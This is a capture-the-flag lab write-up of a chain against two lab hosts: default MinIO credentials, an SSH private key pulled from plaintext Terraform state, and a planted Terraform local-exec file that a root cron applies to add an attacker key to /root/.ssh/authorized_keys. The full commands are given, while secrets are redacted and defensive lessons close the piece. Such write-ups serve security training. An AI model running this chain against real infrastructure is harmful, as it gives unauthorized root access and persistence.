# Lab Brazil — Leaked Terraform State → SSH Key, then a Writable Bucket Feeding a Root GitOps Loop

> **Safety & sharing note:** Live credentials and the final flag values are excluded from this write-up, matching the repo convention. The decoded SSH private key, the MinIO/LocalStack access keys, and both flag strings are described by their role, not printed. The technique is the point, not the secret.

## Lab objective

Two machines behind the Ops Box, inside the "IT Perimeter":

| Codename | IP | Flag | Points |
| --- | --- | --- | --- |
| são paulo | `176.16.205.29` | root | 80 |
| rio de janeiro | `176.16.205.30` | user | 70 |

This is a flag-capture lab (not a quiz). The two machines are **not** independent: the only foothold is on são paulo's exposed services, and everything — including the key to rio and ultimately root on são paulo — chains out from there. Rio is deliberately locked down to SSH only, so its flag is reached with material looted from são paulo.

## Recon map

| Target | Port | Service | Notes |
| --- | --- | --- | --- |
| são paulo | 22 | OpenSSH 8.9p1 | key-only (password auth disabled — confirmed) |
| são paulo | 4566 | LocalStack (TwistedWeb) | AWS emulator: `s3` + `ssm` running, `iam`/`sts` available, `secretsmanager` disabled |
| são paulo | 9000 | MinIO (S3 API) | buckets browsable; **writable** |
| são paulo | 9001 | MinIO Console | `minioadmin`/`minioadmin` logs in but is a restricted (non-admin) user |
| rio de janeiro | 22 | OpenSSH 8.9p1 | only port open; no direct foothold |

Full TCP (`-p-`) and UDP top-50 scans were run on both — nothing else is open.

## Attack chain

```text
MinIO (sao paulo:9000, default/public access)
   -> read bucket "git-backups": terraform source (incl. prod-vpc/backend.tf -> LocalStack S3 backend creds)
LocalStack (sao paulo:4566) S3 -> bucket "tf-state-bucket"
   -> prod/terraform.tfstate contains a tls_private_key resource (OpenSSH private key in PLAINTEXT)
   -> extract + decode key -> ssh ec2-user@rio de janeiro          == USER FLAG (/home/local.txt)
Back on sao paulo:
   -> MinIO buckets are WRITABLE (minioadmin has PutObject)
   -> sao paulo runs `terraform apply` from the git-backups bucket AS ROOT on a ~1-min cron (GitOps loop)
   -> plant a null_resource local-exec .tf that appends our pubkey to /root/.ssh/authorized_keys
   -> cron applies it as root -> ssh root@sao paulo                 == ROOT FLAG (/root/*.txt)
```

## Answers and reasoning (chronological)

| Step | Finding | Evidence |
| --- | --- | --- |
| 1 | são paulo exposes MinIO + LocalStack; rio is SSH-only | nmap `-p-` on both |
| 2 | MinIO default creds work; 3 buckets readable | `aws --endpoint-url :9000 s3 ls` → `git-backups`, `jenkins-backups`, `monitoring-data` |
| 3 | LocalStack has its own S3 bucket `tf-state-bucket` | `aws --endpoint-url :4566 s3 ls` |
| 4 | Terraform **state** leaks an SSH private key in plaintext | `tf-state-bucket/prod/terraform.tfstate` → `tls_private_key.ec2_ssh.private_key_pem` |
| 5 | That key logs into rio as `ec2-user` | `ssh -i key ec2-user@176.16.205.30` succeeds; all other user/host combos denied |
| 6 | **User flag** | `cat /home/local.txt` on rio |
| 7 | rio's `~/.bash_history` reveals the intended win-condition: append our pubkey to `/root/.ssh/authorized_keys` on the target (it used an SSM channel) | `cat ~/.bash_history` |
| 8 | The SSM channel is a dead stub here | `ssm send-command` → `Status: Success` but `TargetCount: 0`; `describe-instance-information` "not implemented" |
| 9 | MinIO buckets are **writable** by our identity | `s3 cp local s3://git-backups/...` → `WRITE OK` |
| 10 | são paulo applies Terraform from `git-backups` as root on a short cron (GitOps loop) | plant `null_resource` + `local-exec` .tf → key added to root within ~1 min |
| 11 | **Root flag** | `ssh root@176.16.205.29` → `cat /root/*.txt`; `id` also shows root is in the `docker` group |

## Step-by-step commands

All commands are run from the Ops Box (Kali). The AWS CLI is used against both MinIO and LocalStack via `--endpoint-url`, because Kali's `mc` is Midnight Commander, not the MinIO client.

### Stage 1 — enumerate the object stores on são paulo

```bash
# MinIO: default credentials, S3-compatible API
aws configure set aws_access_key_id minioadmin
aws configure set aws_secret_access_key minioadmin
aws configure set region us-east-1
aws --endpoint-url http://176.16.205.29:9000 s3 ls                       # git-backups, jenkins-backups, monitoring-data

# LocalStack: separate endpoint, separate buckets
curl -s http://176.16.205.29:4566/_localstack/health | python3 -m json.tool   # s3 + ssm running
aws --endpoint-url http://176.16.205.29:4566 s3 ls                       # tf-state-bucket

# Pull everything readable
aws --endpoint-url http://176.16.205.29:9000 s3 ls s3://git-backups --recursive
aws --endpoint-url http://176.16.205.29:4566 s3 cp s3://tf-state-bucket/prod/terraform.tfstate ./
```

### Stage 2 — extract the SSH key from Terraform state → rio (USER FLAG)

The state file embeds a raw PEM with literal newlines, so it is not valid JSON — pull the key block out with a regex rather than a JSON parser:

```bash
python3 -c "
import re
c = open('terraform.tfstate').read()
m = re.search(r'-----BEGIN OPENSSH PRIVATE KEY-----.*?-----END OPENSSH PRIVATE KEY-----', c, re.S)
open('ec2_ssh_key','w').write(m.group(0) + '\n')
"
chmod 600 ec2_ssh_key

# the key authenticates ec2-user on rio (only this user/host combo works)
ssh -i ec2_ssh_key -o StrictHostKeyChecking=no ec2-user@176.16.205.30
cat /home/local.txt          # user flag — captured and submitted, value redacted here
```

### Stage 3 — read the intent, then find the real channel

```bash
# on rio — the hint
cat ~/.bash_history
# -> ... ssm send-command ... 'commands=["echo <our-pubkey> >> /root/.ssh/authorized_keys"]'
# tells us the win condition: get our key into root's authorized_keys on the target, as root.
```

The SSM channel itself is a no-op here (LocalStack community stub — `send-command` returns success but `TargetCount: 0` and never executes). The working channel is found back on são paulo:

```bash
# MinIO buckets accept writes
echo test > /tmp/t.txt
aws --endpoint-url http://176.16.205.29:9000 s3 cp /tmp/t.txt s3://git-backups/t.txt     # WRITE OK
aws --endpoint-url http://176.16.205.29:9000 s3 rm s3://git-backups/t.txt
```

### Stage 4 — abuse the root GitOps loop (ROOT FLAG)

são paulo runs `terraform apply` from the `git-backups` bucket as root on a ~1-minute cron. A planted Terraform file with a `local-exec` provisioner therefore runs as root on the next cycle. Deliver the exact win-condition from the bash_history hint:

```bash
cat > /tmp/pwn.tf <<'EOF'
resource "null_resource" "k" {
  triggers = { always = timestamp() }
  provisioner "local-exec" {
    command = "mkdir -p /root/.ssh && echo '<our-ssh-ed25519-pubkey>' >> /root/.ssh/authorized_keys"
  }
}
EOF

# plant into each terraform project folder so whichever one is applied picks it up
for p in devops-vpc lambda prod-vpc; do
  aws --endpoint-url http://176.16.205.29:9000 s3 cp /tmp/pwn.tf s3://git-backups/$p/pwn.tf
done

# wait one cron cycle, then log in as root
sleep 90
ssh -i ec2_ssh_key -o StrictHostKeyChecking=no root@176.16.205.29 "id; hostname; cat /root/*.txt"
# uid=0(root) ... groups=...,122(docker)  — root flag captured and submitted, value redacted here
```

Cleanup afterwards (leave the box as found):

```bash
for p in devops-vpc lambda prod-vpc; do
  aws --endpoint-url http://176.16.205.29:9000 s3 rm s3://git-backups/$p/pwn.tf
done
```

## Tooling notes

- **MinIO vs Midnight Commander:** Kali's `mc` is Midnight Commander. Use the AWS CLI with `--endpoint-url http://host:9000` against MinIO's S3 API instead of fighting the binary-name collision.
- **Terraform state ≠ Terraform source.** `.tf` files can use variables and look clean, but `terraform.tfstate` stores computed attribute values — including `tls_private_key.private_key_pem` and other secrets — in **plaintext**. Always read the state, not just the config.
- **The PEM breaks JSON parsers.** The private key inside the state has literal newlines, so `python3 -m json.tool` fails with "Invalid control character." Extract the `-----BEGIN...END-----` block with a regex instead.
- **LocalStack community SSM is a stub.** `send-command` returns `Status: Success` with `TargetCount: 0` and executes nothing; `describe-instance-information` is "not implemented." Don't trust a "Success" here — check `TargetCount`/`CompletedCount`.
- **LocalStack account isolation didn't apply.** The leaked backend access key (`LKIA…`) still resolved to account `000000000000` in v4.6.0 — no hidden namespace. Worth testing, but it was a dead end here.
- **Confirm password auth before cracking hashes.** são paulo's root SSH is key-only; `ssh -o PreferredAuthentications=password` is rejected instantly with no prompt. That made the leaked Jenkins bcrypt hash (from `jenkins-backups/users/admin/config.xml`) useless as an SSH-password lead — don't burn hours on hashcat for a password that has nowhere to go.

## Security lessons

- **Never store secrets in Terraform state unprotected.** State is the single richest loot target in an IaC environment: it holds generated keys, passwords, and tokens in plaintext. State buckets need encryption at rest, strict access control, and ideally the secret-bearing resources moved out of state entirely.
- **Object stores default to too much trust.** MinIO with default `minioadmin` creds and public/writable buckets is an immediate foothold. Rotate root credentials, scope bucket policies to least privilege, and never leave buckets world-readable or world-writable.
- **A GitOps loop that applies untrusted content as root is remote code execution by design.** If a privileged process pulls Terraform/scripts from a mutable store and applies them automatically, anyone who can write to that store owns the host. The store must be write-restricted, content must be signed/verified, and the apply step should not run as root.
- **Defence in depth matters:** the SSH key leak, the writable bucket, and the root GitOps cron were each individually a serious misconfiguration — chained, they turned "read a public bucket" into full root on a box with no exploitable network service at all.

## Interview summary

> são paulo exposed MinIO and a LocalStack AWS emulator. MinIO's default credentials gave read access to backup buckets, and LocalStack's S3 held a Terraform state file that leaked an SSH private key in plaintext — that key logged me into rio de janeiro as a normal user for the first flag. rio's shell history spelled out the intended win-condition: append my public key to root's authorized_keys on the target. The SSM channel it suggested was a non-functional LocalStack stub, but I noticed the MinIO buckets were writable and that são paulo was running `terraform apply` from one of those buckets as root on a short cron. I planted a Terraform file with a local-exec provisioner that added my key to root's authorized_keys; the root cron applied it within a minute, and I SSH'd in as root for the second flag. The whole chain turned "read a public bucket" into root on a machine with no directly exploitable network service.

*Flags submitted: 2/2 · Points: 150/150*
